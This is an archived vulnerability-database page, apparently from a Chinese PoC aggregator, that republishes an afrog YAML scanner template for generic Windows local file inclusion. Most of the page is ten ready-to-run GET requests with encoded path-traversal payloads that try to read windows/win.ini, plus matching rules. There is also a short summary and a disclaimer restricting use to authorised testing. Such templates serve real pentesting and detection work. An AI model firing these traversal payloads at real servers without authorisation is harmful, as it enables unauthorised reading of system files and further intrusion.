---
title: 'generic-windows-lfi: Generic Windows based LFI Test'
cve: ''
severity: 高危
type: ''
vendor: microsoft
product: Generic Windows
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/generic-windows-lfi.yaml
biupoc_url: https://poc.biu.life/ti/dQta5Geoigcp7O9xwTWBNnh4jnLQefBLQywuFfaFu3JWuXKYdwLsIarWllQ17pCfJS9HbJo3twkkLVt_zJkFCr5G
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-windows-lfi.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/generic-windows-lfi.yaml
- https://github.com/saadibabar/LFIcheckwindows
- https://security.stackexchange.com/questions/239419/windows-file-to-look-for-to-test-lfi
- https://adeadfed.com/posts/testing-lfi-in-windows-how-i-never-got-a-30000-bounty/
- https://hackviser.com/tactics/pentesting/web/lfi-rfi
- https://s4e.io/tools/windows-based-local-file-inclusion-lfi-vulnerability-scanner
- https://gracefulsecurity.com/path-traversal-cheat-sheet-windows/
---

# generic-windows-lfi: Generic Windows based LFI Test

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dQta5Geoigcp7O9xwTWBNnh4jnLQefBLQywuFfaFu3JWuXKYdwLsIarWllQ17pCfJS9HbJo3twkkLVt_zJkFCr5G) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Generic Windows
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Searches for /windows/win.ini on passed URLs

## PoC

```yaml
id: generic-windows-lfi

info:
  name: Generic Windows based LFI Test
  author: mesaglio,sushantkamble
  severity: high
  description: |-
    Searches for /windows/win.ini on passed URLs
  tags: windows,lfi
  created: 2023/11/14

rules:
  r0:
    request:
      method: GET
      path: /..0x5c..0x5c..0x5c..0x5c..0x5c..0x5c..0x5c..0x5cwindows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r1:
    request:
      method: GET
      path: /./../../../../../../../../../../windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r2:
    request:
      method: GET
      path: /.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/.%252e/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r3:
    request:
      method: GET
      path: /.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./.%5C%5C./windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r4:
    request:
      method: GET
      path: /%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2e%2ewindows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r5:
    request:
      method: GET
      path: /%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r6:
    request:
      method: GET
      path: /%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/%c0%ae%c0%ae/windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r7:
    request:
      method: GET
      path: /?redirect=..%2f..%2f..%2f..%2fwindows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r8:
    request:
      method: GET
      path: /?page=..%2f..%2f..%2f..%2f..%2fwindows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
  r9:
    request:
      method: GET
      path: /?url=..%2f..%2f..%2f..%2f..%2f..%2fwindows/win.ini
    expression: response.status == 200 && response.body.bcontains(b'bit app support') && response.body.bcontains(b'fonts') && response.body.bcontains(b'extensions')
expression: r0() || r1() || r2() || r3() || r4() || r5() || r6() || r7() || r8() || r9()
```

独立文件：[`pocs/2025/2025_generic-windows-lfi-generic-windows-based-lfi-test.yaml`](../../pocs/2025/2025_generic-windows-lfi-generic-windows-based-lfi-test.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/generic-windows-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/generic-windows-lfi.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/generic-windows-lfi.yaml
- https://github.com/saadibabar/LFIcheckwindows
- https://security.stackexchange.com/questions/239419/windows-file-to-look-for-to-test-lfi
- https://adeadfed.com/posts/testing-lfi-in-windows-how-i-never-got-a-30000-bounty/
- https://hackviser.com/tactics/pentesting/web/lfi-rfi
- https://s4e.io/tools/windows-based-local-file-inclusion-lfi-vulnerability-scanner
- https://gracefulsecurity.com/path-traversal-cheat-sheet-windows/
